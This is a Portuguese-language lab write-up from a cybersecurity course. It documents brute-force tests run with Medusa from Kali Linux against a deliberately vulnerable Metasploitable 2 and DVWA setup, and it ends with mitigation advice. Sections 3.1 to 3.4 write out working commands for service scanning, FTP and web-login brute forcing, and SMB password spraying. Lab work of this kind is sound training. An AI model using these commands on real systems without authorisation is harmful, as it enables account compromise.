# Auditoria de Segurança: Ataques de Força Bruta com Medusa e Kali Linux

Este repositório contém a documentação e os materiais do desafio prático realizado para a formação de segurança cibernética na DIO. O objetivo é simular ataques de força bruta em um ambiente controlado para entender vulnerabilidades e propor medidas de mitigação.

## 1. Cenário e Ambiente
Para garantir a segurança e a ética dos testes, o ambiente foi isolado em uma rede virtual:
- **Atacante:** Kali Linux (IP: `192.168.56.101`)
- **Alvo:** Metasploitable 2 (IP: `192.168.56.102`)
- **Rede:** VirtualBox Host-Only Adapter

## 2. Ferramentas Utilizadas
- **Nmap:** Mapeamento de serviços e portas abertas.
- **Medusa:** Ferramenta de força bruta modular, rápida e paralela.
- **DVWA (Damn Vulnerable Web Application):** Aplicação web deliberadamente vulnerável.
- **Wordlists:** Listas personalizadas de usuários e senhas para os testes.

## 3. Execução dos Testes

### 3.1. Reconhecimento
O primeiro passo foi identificar os serviços ativos no alvo:
```bash
nmap -sV 192.168.56.102
```

### 3.2. Ataque de Força Bruta em FTP
Utilizando o Medusa para tentar descobrir credenciais de acesso ao serviço FTP (porta 21):
```bash
medusa -h 192.168.56.102 -u admin -P wordlist_senhas.txt -M ftp
```
*Resultado: Sucesso ao identificar a senha do usuário 'admin' após percorrer a wordlist.*

### 3.3. Automação em Formulário Web (DVWA)
Simulação de ataque contra o formulário de login do DVWA configurado no nível 'Low':
```bash
medusa -h 192.168.56.102 -u admin -P common_passwords.txt -M http -m DIR:/dvwa/login.php
```

### 3.4. Password Spraying em SMB
Tentativa de validar uma única senha comum contra diversos usuários enumerados no serviço SMB:
```bash
medusa -h 192.168.56.102 -U users.txt -p Password123 -M smbnt
```

## 4. Mitigação e Prevenção
Com base nos testes, as seguintes medidas são recomendadas para prevenir ataques de força bruta:
1. **Políticas de Senhas Fortes:** Implementação de requisitos mínimos de complexidade e tamanho.
2. **Bloqueio de Conta (Account Lockout):** Bloquear temporariamente a conta após X tentativas falhas.
3. **Autenticação de Dois Fatores (2FA):** Adicionar uma camada extra de segurança além da senha.
4. **Rate Limiting:** Limitar a frequência de requisições por IP ou usuário.
5. **Monitoramento de Logs:** Analisar picos de tentativas de login falhas (401 Unauthorized).

## 5. Conclusão
A prática demonstrou a eficiência do Medusa em explorar serviços com credenciais fracas. A facilidade com que os serviços foram comprometidos reforça a necessidade crítica de configurações de segurança robustas e monitoramento constante.

---
*Este projeto foi desenvolvido para fins educacionais.*